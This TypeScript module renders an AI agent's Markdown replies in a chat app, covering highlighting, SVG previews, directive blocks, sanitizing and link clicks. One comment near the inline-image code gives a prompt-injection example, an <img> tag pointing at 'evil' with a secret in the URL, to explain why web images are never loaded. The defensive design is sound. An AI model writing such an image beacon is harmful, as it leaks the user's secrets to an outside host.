import { Marked, type Parser, type Token } from 'marked'
import { alertExtension, CALLOUTS, directiveExtension, directiveOpenRenderer, directiveTextRenderer, groupPanels, type DirectiveToken, type Panel, type StepStatus, type StepsList } from './directives'
import DOMPurify from 'dompurify'
import hljs from 'highlight.js/lib/core'
import bash from 'highlight.js/lib/languages/bash'
import c from 'highlight.js/lib/languages/c'
import cpp from 'highlight.js/lib/languages/cpp'
import csharp from 'highlight.js/lib/languages/csharp'
import css from 'highlight.js/lib/languages/css'
import diff from 'highlight.js/lib/languages/diff'
import dockerfile from 'highlight.js/lib/languages/dockerfile'
import dos from 'highlight.js/lib/languages/dos'
import go from 'highlight.js/lib/languages/go'
import ini from 'highlight.js/lib/languages/ini'
import java from 'highlight.js/lib/languages/java'
import javascript from 'highlight.js/lib/languages/javascript'
import json from 'highlight.js/lib/languages/json'
import kotlin from 'highlight.js/lib/languages/kotlin'
import lua from 'highlight.js/lib/languages/lua'
import makefile from 'highlight.js/lib/languages/makefile'
import markdown from 'highlight.js/lib/languages/markdown'
import php from 'highlight.js/lib/languages/php'
import powershell from 'highlight.js/lib/languages/powershell'
import python from 'highlight.js/lib/languages/python'
import ruby from 'highlight.js/lib/languages/ruby'
import rust from 'highlight.js/lib/languages/rust'
import scss from 'highlight.js/lib/languages/scss'
import sql from 'highlight.js/lib/languages/sql'
import swift from 'highlight.js/lib/languages/swift'
import typescript from 'highlight.js/lib/languages/typescript'
import xml from 'highlight.js/lib/languages/xml'
import yaml from 'highlight.js/lib/languages/yaml'
import { i18n, t } from './i18n.svelte'
import { copyFrom } from './clipboard'
import { Lru } from './lru'
import { fileHref } from './filerefs'
import type { LocalFiles } from './localFiles.svelte'

// Each definition brings its own aliases too (cs, ps1, rb, toml, bat, h, hpp…).
const langs: Record<string, any> = {
  bash, c, cpp, csharp, css, diff, dockerfile, dos, go, ini, java, javascript, json, kotlin, lua, makefile, markdown,
  php, powershell, python, ruby, rust, scss, sql, swift, typescript, xml, yaml,
}
for (const [name, def] of Object.entries(langs)) hljs.registerLanguage(name, def)
hljs.registerAliases(['sh', 'shell', 'zsh', 'console'], { languageName: 'bash' })
hljs.registerAliases(['js', 'jsx', 'mjs'], { languageName: 'javascript' })
hljs.registerAliases(['ts', 'tsx'], { languageName: 'typescript' })
hljs.registerAliases(['html', 'svg'], { languageName: 'xml' })
hljs.registerAliases(['yml'], { languageName: 'yaml' })
hljs.registerAliases(['py'], { languageName: 'python' })
hljs.registerAliases(['rs'], { languageName: 'rust' })
hljs.registerAliases(['kt'], { languageName: 'kotlin' })
hljs.registerAliases(['patch'], { languageName: 'diff' })
hljs.registerAliases(['vue', 'svelte', 'xaml', 'csproj', 'props', 'targets', 'resx'], { languageName: 'xml' })
// Oracle PL/SQL sources: package spec and body, procedure, function, trigger, type.
hljs.registerAliases(['pks', 'pkb', 'pls', 'plsql', 'prc', 'fnc', 'trg', 'tps', 'tpb'], { languageName: 'sql' })

// Files known by name rather than by extension.
const byName: Record<string, string> = { dockerfile: 'dockerfile', makefile: 'makefile', gnumakefile: 'makefile' }

/** The highlight.js language for a file path, or undefined when none fits. */
export function langForPath(path?: string): string | undefined {
  const base = (path ?? '').split(/[\\/]/).pop()!.toLowerCase()
  if (byName[base]) return byName[base]
  const dot = base.lastIndexOf('.')
  const ext = dot >= 0 ? base.slice(dot + 1) : ''
  return ext && hljs.getLanguage(ext) ? ext : undefined
}

function escapeHtml(s: string): string {
  return s.replace(/[&<>"']/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[ch]!)
}

export function highlight(code: string, lang?: string): string {
  const l = (lang ?? '').trim().split(/\s+/)[0].toLowerCase()
  if (l && hljs.getLanguage(l)) {
    try {
      return hljs.highlight(code, { language: l, ignoreIllegals: true }).value
    } catch {
      /* fall through */
    }
  }
  return escapeHtml(code)
}

/**
 * Highlights code as a whole, so strings and comments spanning lines stay
 * right, and returns the HTML of each line: a span open at a line break is
 * closed at its end and reopened on the next.
 */
export function highlightLines(code: string, lang?: string): string[] {
  const html = highlight(code, lang)
  const lines: string[] = []
  const open: string[] = []
  const tag = /<span[^>]*>|<\/span>|\n/g
  let line = ''
  let last = 0
  for (let m = tag.exec(html); m; m = tag.exec(html)) {
    line += html.slice(last, m.index)
    last = tag.lastIndex
    if (m[0] === '\n') {
      lines.push(line + '</span>'.repeat(open.length))
      line = open.join('')
    } else {
      if (m[0] === '</span>') open.pop()
      else open.push(m[0])
      line += m[0]
    }
  }
  lines.push(line + html.slice(last) + '</span>'.repeat(open.length))
  return lines
}

/**
 * The SVG document in a code block: one labelled svg, or xml/html whose root
 * is an svg element. Undefined for any other block.
 */
export function svgSource(text: string, lang: string): string | undefined {
  const l = lang.toLowerCase()
  if (l === 'svg') return text
  if ((l === 'xml' || l === 'html') && /^\s*(?:<\?xml[^>]*>\s*)?(?:<!--[\s\S]*?-->\s*)*<svg[\s>]/i.test(text)) return text
  return undefined
}

/**
 * An SVG as an image URL. Loaded as an image, the browser runs none of its
 * scripts and fetches nothing it links to, so an SVG the model wrote is safe
 * to show.
 */
export function svgDataUrl(source: string): string {
  return 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(source)
}

// The colours omp tells the model to draw with (var(--fg), --c1…--c6, …),
// set to pipa's theme. An SVG loaded as an image sees none of the page's CSS.
const svgTokens = {
  '--fg': '--text',
  '--muted': '--text-dim',
  '--border': '--border',
  '--surface': '--bg-elev2',
  '--accent': '--accent',
  '--success': '--ok',
  '--warning': '--warn',
  '--error': '--err',
  '--c2': '--ok',
  '--c5': '--accent-2',
  '--c6': '--err',
}
function svgTheme(): string {
  const css = getComputedStyle(document.documentElement)
  const tokens = Object.entries(svgTokens).map(([name, token]) => `${name}:${css.getPropertyValue(token).trim()};`)
  return `:root{${tokens.join('')}--c1:#5fb0f0;--c3:#f2a65a;--c4:#c792ea;color:var(--fg)}`
}

/**
 * The SVG with the theme colours defined, when it draws with them (var(--…)
 * or currentColor); undefined for one drawn with colours of its own.
 */
export function themedSvg(source: string): string | undefined {
  if (!/var\(\s*--|currentColor/i.test(source)) return undefined
  const open = /<svg\b[^>]*>/i.exec(source)
  if (!open) return undefined
  const at = open.index + open[0].length
  return `${source.slice(0, at)}<style>${svgTheme()}</style>${source.slice(at)}`
}

/** An image a reply shows with <img src="...">, as omp lets the model write it. */
export interface InlineImage {
  src: string
  alt: string
  /** A CSS width or height (128, 50%, 20em), when given. */
  width?: string
  height?: string
}

const imgTag = /^\s*<img\b((?:[^>"']|"[^"]*"|'[^']*')*?)\s*\/?>\s*$/i
// The lookbehind keeps the search from starting again at each letter of a name without a value.
const attr = /(?<![\w-])([a-z][\w-]*)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'>]+))/gi
const cssSize = /^\d+(?:\.\d+)?(?:px|%|vw|vh|ch|em|rem)?$/

/** The image of raw HTML that is one <img> tag and nothing else; undefined for any other HTML. */
export function inlineImage(html: string): InlineImage | undefined {
  const tag = imgTag.exec(html)
  if (!tag) return undefined
  const attrs: Record<string, string> = {}
  for (const m of tag[1].matchAll(attr)) attrs[m[1].toLowerCase()] = unescapeHtml(m[2] ?? m[3] ?? m[4])
  const src = attrs.src?.trim()
  if (!src) return undefined
  const size = (v: string | undefined) => (v != null && cssSize.test(v.trim()) ? v.trim() : undefined)
  return { src, alt: attrs.alt ?? '', width: size(attrs.width), height: size(attrs.height) }
}

function unescapeHtml(s: string): string {
  return s.replace(/&(amp|lt|gt|quot|#39|apos);/g, (_, e: string) => ({ amp: '&', lt: '<', gt: '>', quot: '"', '#39': "'", apos: "'" })[e]!)
}

/**
 * data: images load as they are; a file of the conversation (a path, file:) waits in
 * data-src until the Markdown component reads it. A web image is never fetched: the
 * URL could carry data out (a prompt injection writes <img src="https://evil/?d=secret">),
 * so it shows as a link the user opens in the browser if they choose. The page's CSP
 * (img-src) blocks it too.
 */
function inlineImageHtml(img: InlineImage): string {
  if (/^https?:/i.test(img.src)) {
    const label = t('message.remoteImage', { alt: img.alt || img.src })
    return `<a class="remote-img" href="${escapeHtml(img.src)}" title="${escapeHtml(img.src)}">${escapeHtml(label)}</a>`
  }
  // A bare number is pixels, as in the HTML attribute.
  const css = (prop: string, v: string | undefined) => {
    if (!v) return ''
    const unit = /\d$/.test(v) ? 'px' : ''
    return `${prop}:${v}${unit};`
  }
  const style = css('width', img.width) + css('height', img.height)
  return (
    `<img class="inline-img" alt="${escapeHtml(img.alt)}" title="${escapeHtml(img.alt)}"` +
    (style ? ` style="${style}"` : '') +
    (/^data:image\//i.test(img.src) ? ` src="${escapeHtml(img.src)}">` : ` data-src="${escapeHtml(img.src)}">`)
  )
}

/** SVG sources that loaded as images: a reply re-rendered while streaming shows them at once. */
export const loadedSvgs = new Set<string>()

const STEP_GLYPH: Record<StepStatus, string> = { done: '✓', failed: '✕', pending: '' }

/** A step list of a `steps` block: a vertical timeline, each step marked by its status. */
function stepsHtml(parser: Parser, list: StepsList): string {
  const items = (list.steps ?? []).map(
    (s) =>
      `<li class="step ${s.status}"><span class="step-mark" aria-label="${t(`md.step.${s.status}`)}">${STEP_GLYPH[s.status]}</span>` +
      `<div class="step-body">${parser.parse(s.tokens)}</div></li>`,
  )
  return `<ol class="steps">${items.join('')}</ol>`
}

/** A tab group: a tab bar (Markdown.svelte switches it, by click or arrows) over its panels, the first shown. */
function tabsHtml(parser: Parser, panels: Panel[]): string {
  const tabs = panels.map(
    (p, i) =>
      `<button type="button" class="tab" role="tab" data-tab="${i}" aria-selected="${i === 0}" tabindex="${i === 0 ? 0 : -1}">` +
      `${p.member.title.length ? parser.parseInline(p.member.title) : t('md.tab', { n: i + 1 })}</button>`,
  )
  const bodies = panels.map((p, i) => `<div class="tabpanel" role="tabpanel"${i ? ' hidden' : ''}>${parser.parse(p.blocks)}</div>`)
  return `<div class="tabs" data-tabs><div class="tablist" role="tablist">${tabs.join('')}</div>${bodies.join('')}</div>`
}

/** Columns side by side, one under the other when the reply is narrow (style.css). */
function columnsHtml(parser: Parser, panels: Panel[]): string {
  const cols = panels.map(
    (p) => `<div class="column">${p.member.title.length ? `<div class="column-title">${parser.parseInline(p.member.title)}</div>` : ''}${parser.parse(p.blocks)}</div>`,
  )
  return `<div class="columns"><div class="columns-grid">${cols.join('')}</div></div>`
}

function directiveHtml(parser: Parser, d: DirectiveToken): string {
  const head = d.title.length ? parser.parseInline(d.title) : ''
  const titled = head ? `<div class="block-title">${head}</div>` : ''
  if (CALLOUTS.includes(d.name)) {
    return `<div class="callout ${d.name}"><div class="callout-title">${head || t(`md.${d.name}` as 'md.note')}</div>${parser.parse(d.tokens)}</div>`
  }
  if (d.name === 'details') return `<details class="fold"><summary>${head || t('md.details')}</summary>${parser.parse(d.tokens)}</details>`
  if (d.name === 'tabs' || d.name === 'tab' || d.name === 'columns' || d.name === 'column') {
    const panels = groupPanels(d)
    // A group with no member in it shows its body as it is.
    if (!panels) return `<div class="block ${d.name}">${titled}${parser.parse(d.tokens)}</div>`
    const group = d.name.startsWith('tab') ? tabsHtml(parser, panels) : columnsHtml(parser, panels)
    // A lone tab's or column's title is its label; a group's own title goes above it.
    const own = d.name === 'tabs' || d.name === 'columns' ? titled : ''
    return own ? `<div class="block">${own}${group}</div>` : group
  }
  if (d.name === 'steps') {
    const body = d.tokens.map((c) => (c.type === 'list' && (c as StepsList).steps ? stepsHtml(parser, c as StepsList) : parser.parse([c]))).join('')
    return `<div class="block steps">${titled}${body}</div>`
  }
  return `<div class="block ${d.name}">${titled}${parser.parse(d.tokens)}</div>`
}

const md = new Marked({
  gfm: true,
  breaks: false,
  extensions: [
    {
      ...directiveExtension,
      renderer(tok) {
        return directiveHtml(this.parser, tok as unknown as DirectiveToken)
      },
    },
    {
      ...alertExtension,
      renderer(tok) {
        return directiveHtml(this.parser, tok as unknown as DirectiveToken)
      },
    },
    directiveOpenRenderer,
    directiveTextRenderer,
  ],
  renderer: {
    // Raw HTML from the model is shown as text, never rendered; a lone <img> tag is the one exception.
    html({ text }) {
      const img = inlineImage(text)
      return img ? inlineImageHtml(img) : escapeHtml(text)
    },
    // ![alt](src): the same rules as <img>, so a web image is a link and a file is read from disk.
    image({ href, text }) {
      return inlineImageHtml({ src: href, alt: text })
    },
    // A link to a file keeps its address through the sanitizer; the renderer is still marked's.
    link(token) {
      // One of omp's own files: it leads somewhere once Markdown.svelte knows that omp says where.
      if (/^local:\/\//i.test(token.href)) {
        const title = token.title ? ` title="${escapeHtml(token.title)}"` : ''
        return `<a data-local="${escapeHtml(token.href)}"${title}>${this.parser.parseInline(token.tokens)}</a>`
      }
      token.href = fileHref(token.href)
      return false
    },
    code({ text, lang }) {
      const label = (lang ?? '').trim().split(/\s+/)[0]
      // Drawn by drawDiagrams once on screen; until then, or if it does not parse, the source shows.
      if (label.toLowerCase() === 'mermaid') {
        return (
          `<div class="code drawing" data-mermaid><div class="code-head"><span>mermaid</span><span class="actions">` +
          `<button class="toggle" data-toggle>${t('message.showSource')}</button>` +
          `<button class="copy" data-copy>${t('message.copy')}</button></span></div>` +
          `<pre><code>${escapeHtml(text)}</code></pre><div class="diagram"></div></div>`
        )
      }
      // The source shows until the image loads; one that does not (broken, still streaming) stays code.
      const svg = svgSource(text, label)
      if (svg != null) {
        const themed = themedSvg(svg)
        return (
          `<div class="code drawing${loadedSvgs.has(svg) ? ' drawn' : ''}${themed != null ? ' themed' : ''}" data-svg><div class="code-head"><span>${escapeHtml(label)}</span><span class="actions">` +
          `<button class="toggle" data-toggle>${t('message.showSource')}</button>` +
          `<button class="copy" data-copy>${t('message.copy')}</button></span></div>` +
          `<pre><code class="hljs">${highlight(text, 'xml')}</code></pre>` +
          `<div class="diagram"><img alt="${escapeHtml(t('message.svgImage'))}" src="${svgDataUrl(themed ?? svg)}"></div></div>`
        )
      }
      return (
        `<div class="code"><div class="code-head"><span>${escapeHtml(label || t('message.plainText'))}</span>` +
        `<button class="copy" data-copy>${t('message.copy')}</button></div>` +
        `<pre><code class="hljs">${highlight(text, label)}</code></pre></div>`
      )
    },
  },
})

/**
 * The text a reply shows, without its markdown: what search looks in. Blocks
 * end with a line break; images, which show no text, are left out.
 */
export function markdownText(src: string): string {
  const out: string[] = []
  const walk = (tokens: Token[]) => {
    for (const tok of tokens) {
      const any = tok as Token & { tokens?: Token[]; title?: Token[]; text?: string }
      if (tok.type === 'image' || tok.type === 'space') continue
      if (tok.type === 'list') {
        for (const item of tok.items) {
          walk(item.tokens)
          out.push('\n')
        }
      } else if (tok.type === 'table') {
        for (const cell of tok.header) walk(cell.tokens)
        for (const row of tok.rows) for (const cell of row) walk(cell.tokens)
      } else if (tok.type === 'directive') {
        const d = tok as unknown as DirectiveToken
        const panels = d.name === 'tabs' || d.name === 'tab' ? groupPanels(d) : undefined
        // A title of its own, a lone tab's being its label; else the one the page gives it.
        if (d.title.length && !(panels && d.name === 'tab')) walk(d.title)
        else if (d.name === 'details' || CALLOUTS.includes(d.name)) out.push(t(`md.${d.name}` as 'md.note'))
        out.push('\n')
        if (!panels) walk(d.tokens)
        // As on the page: every tab, then what is under each.
        panels?.forEach((p, i) => {
          if (p.member.title.length) walk(p.member.title)
          else out.push(t('md.tab', { n: i + 1 }))
          out.push('\n')
        })
        panels?.forEach((p) => walk(p.blocks))
      } else if (any.tokens?.length || any.title?.length) {
        if (any.title) walk(any.title)
        walk(any.tokens ?? [])
      } else if (typeof any.text === 'string') out.push(any.text)
      if (tok.type === 'paragraph' || tok.type === 'heading' || tok.type === 'code') out.push('\n')
    }
  }
  walk(md.lexer(src))
  return out.join('')
}

/** What a reply is called in a list: its first heading, else its first line with text, without markdown. */
export function headline(src: string, max = 60): string {
  const heading = md.lexer(src).find((tok) => tok.type === 'heading' && markdownText(tok.raw).trim())
  const line = (text: string) => text.split('\n').find((l) => l.trim())?.trim() ?? ''
  const chars = [...(line(markdownText(heading?.raw ?? src)) || line(src))]
  if (chars.length <= max) return chars.join('')
  const cut = chars.slice(0, max).join('')
  // At the end of a word, unless that leaves little.
  const space = cut.lastIndexOf(' ')
  return (space > max / 2 ? cut.slice(0, space) : cut).trimEnd() + '…'
}

/** The reply as HTML, before sanitizing; breaks: each line break is one on screen. */
export function markdownHtml(src: string, breaks = false): string {
  return md.parse(src, { async: false, breaks }) as string
}

/** A text rendered. */
export interface Rendered {
  /** the HTML of each of its blocks (a paragraph, a list, a code block…), in order */
  blocks: string[]
  /** the text and how it was rendered */
  key: string
  /** what a longer text that starts with this one takes from it: the blocks before `at`, which nothing after them changes */
  settled?: { at: number; blocks: number }
}

// Enough for every reply of a long conversation, so scrolling back renders none twice.
const cache = new Lru<string, string[]>(3000)

/**
 * Renders a text, block by block. before is its last render: when the text only
 * grew since (a reply streaming), just its last blocks are read again, as the
 * whole of a long reply for every few words is more than a processor can do.
 */
export function renderMarkdown(text: string, breaks = false, before?: Rendered): Rendered {
  const src = text.replace(/\r\n?/g, '\n')
  // The code block header is translated, so a language switch needs new HTML.
  const key = `${i18n.locale}\0${breaks ? 'b' : ''}\0${src}`
  const hit = cache.get(key)
  if (hit) return { blocks: hit, key }
  const grew = before && key.startsWith(before.key) ? before : undefined
  const options = { ...md.defaults, breaks }
  let from = grew?.settled?.at ?? 0
  let tokens = md.lexer(src.slice(from), options)
  // A link's definition reaches the whole text, back to its start too.
  const links = Object.keys(tokens.links).length > 0
  if (links && from) {
    from = 0
    tokens = md.lexer(src, options)
  }
  const blocks = from ? grew!.blocks.slice(0, grew!.settled!.blocks) : []
  let settled = { at: from, blocks: blocks.length }
  // The last block may go on, and take in the one before it (a tab after a tab): both are read again.
  let open = tokens.filter((tok) => tok.type !== 'space').length - 2
  let at = from
  let whole = true
  for (const tok of tokens) {
    if (tok.type !== 'space' && open-- === 0) settled = { at, blocks: blocks.length }
    const html = sanitize(md.parser([tok], options))
    if (html) blocks.push(html)
    whole &&= src.startsWith(tok.raw, at)
    at += tok.raw.length
  }
  // Each version of a growing text takes the place of the one before.
  if (grew) cache.delete(grew.key)
  cache.set(key, blocks)
  return { blocks, key, settled: whole && !links ? settled : undefined }
}

// DOMPurify's default list plus file: URLs and Windows drive paths (C:\x),
// which it would read as an unknown scheme and drop.
const allowedUri =
  /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp|matrix|file):|[a-z]:[\\/]|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i

// A sanitizer of its own, its settings read once: given with each call, reading them costs more than the sanitizing.
let purifier: ReturnType<typeof DOMPurify> | undefined
export function sanitize(html: string): string {
  if (!purifier) {
    purifier = DOMPurify(window)
    purifier.setConfig({
      ADD_ATTR: ['data-copy', 'data-mermaid', 'data-svg', 'data-toggle', 'data-src', 'data-local'],
      ALLOWED_URI_REGEXP: allowedUri,
    })
  }
  return purifier.sanitize(html)
}

/** The tab a conversation is in, and the machine that one runs on ("" for this one). */
export interface TabOrigin {
  readonly id: string
  readonly host: string
  /** omp's local:// files of its conversation */
  readonly locals?: LocalFiles
}

/**
 * Context key for the conversation a reply belongs to: its tab, its folder,
 * which relative file links resolve against, and where to report a link that
 * cannot open.
 */
export const conversationLinks = Symbol('conversationLinks')
export interface ConversationLinks {
  tab(): TabOrigin
  cwd(): string
  fail(message: string): void
  /**
   * Opens a file of the conversation (lib/open.ts), from its folder unless it was
   * found from another (`FoundPath.base`). image: the one its read returned, to
   * show if the file is gone.
   */
  open(path: string, at: { line?: number; col?: number }, e?: MouseEvent | KeyboardEvent, base?: string, image?: string): void
  /** Follows a link to a file or folder, by its address: what it opens in depends on what is there. */
  follow(address: string, at: { line?: number; col?: number }, e: MouseEvent, base?: string): void
  /** Opens a file a prompt mentions, as a link to it does. */
  mentioned(path: string): void
  /** Opens a media file a tool made, by its whole path: in the viewer, or in the app of its type. */
  media(path: string, e: MouseEvent): void
  /** Whether a click can open omp's local:// files, which the first call asks omp: on this machine only. */
  takesLocal?(): boolean
  /** Opens one of them, its address as written, as a link to a file does, or a file named in the text. */
  openLocal?(address: string, e: MouseEvent, link?: boolean): void
  /** Where these paths lead, absolute or relative to the folder, or else to one added to it; those that lead nowhere are left out. */
  existing(paths: string[]): Promise<Map<string, FoundPath>>
}

/** A path of a reply that is there. */
export interface FoundPath {
  /** the folder it is relative to, "" when it is absolute */
  base: string
  /** the whole path */
  path: string
  dir: boolean
}

/** Where links in a reply lead: web pages, or files of the conversation. */
export interface LinkTarget {
  openUrl(url: string): void
  /** A local file link as written: relative to the conversation folder, absolute or file:. */
  openPath(href: string, e: MouseEvent): void
  /** A file named in inline code, at its line. */
  openFile?(path: string, line: number | undefined, col: number | undefined, e: MouseEvent): void
  /** One of omp's local:// files; link: a link leads to it, and inline code does not name it. */
  openLocal?(address: string, e: MouseEvent, link: boolean): void
}

/** Handles clicks on copy buttons and links inside rendered markdown. */
export function markdownClick(ev: MouseEvent, links: LinkTarget) {
  const target = ev.target as HTMLElement
  const copy = target.closest('[data-copy]')
  if (copy) {
    const code = copy.closest('.code')?.querySelector('code')?.textContent ?? ''
    void copyFrom(copy, code)
    ev.preventDefault()
    return
  }
  const toggle = target.closest('[data-toggle]')
  if (toggle) {
    const block = toggle.closest('.code')
    const showing = block?.classList.toggle('source')
    const drawing = block?.hasAttribute('data-svg') ? 'message.showImage' : 'message.showDiagram'
    toggle.textContent = t(showing ? drawing : 'message.showSource')
    ev.preventDefault()
    return
  }
  const named = target.closest<HTMLElement>('code[data-path]')
  if (named && links.openFile) {
    const n = (v?: string) => (v ? Number(v) : undefined)
    links.openFile(named.dataset.path!, n(named.dataset.line), n(named.dataset.col), ev)
    ev.preventDefault()
    return
  }
  const local = target.closest<HTMLElement>('a[data-local], code[data-local]')
  if (local) {
    const link = local.matches('a')
    if (!link || local.hasAttribute('href')) links.openLocal?.(local.dataset.local!, ev, link)
    ev.preventDefault()
    return
  }
  // A link in a diagram label is the model's text, not a place to go.
  if (target.closest('.diagram')) {
    ev.preventDefault()
    return
  }
  const a = target.closest('a') as HTMLAnchorElement | null
  if (!a) return
  ev.preventDefault()
  const href = hrefOf(a)
  if (/^https?:/i.test(href)) links.openUrl(href)
  else if (isLocal(href)) links.openPath(href, ev)
}

/** A link as the reply wrote it: a.href resolves a relative one against the app's own page. */
export function hrefOf(a: Element): string {
  return a.getAttribute('href')?.trim() ?? ''
}

/** Whether a link leads to a local file: a path, relative or absolute, or a file: address. */
export function isLocal(href: string): boolean {
  return /^(?:file:|[a-z]:[\\/])/i.test(href) || (!!href && !href.startsWith('#') && !/^[a-z][a-z0-9+.-]*:/i.test(href))
}
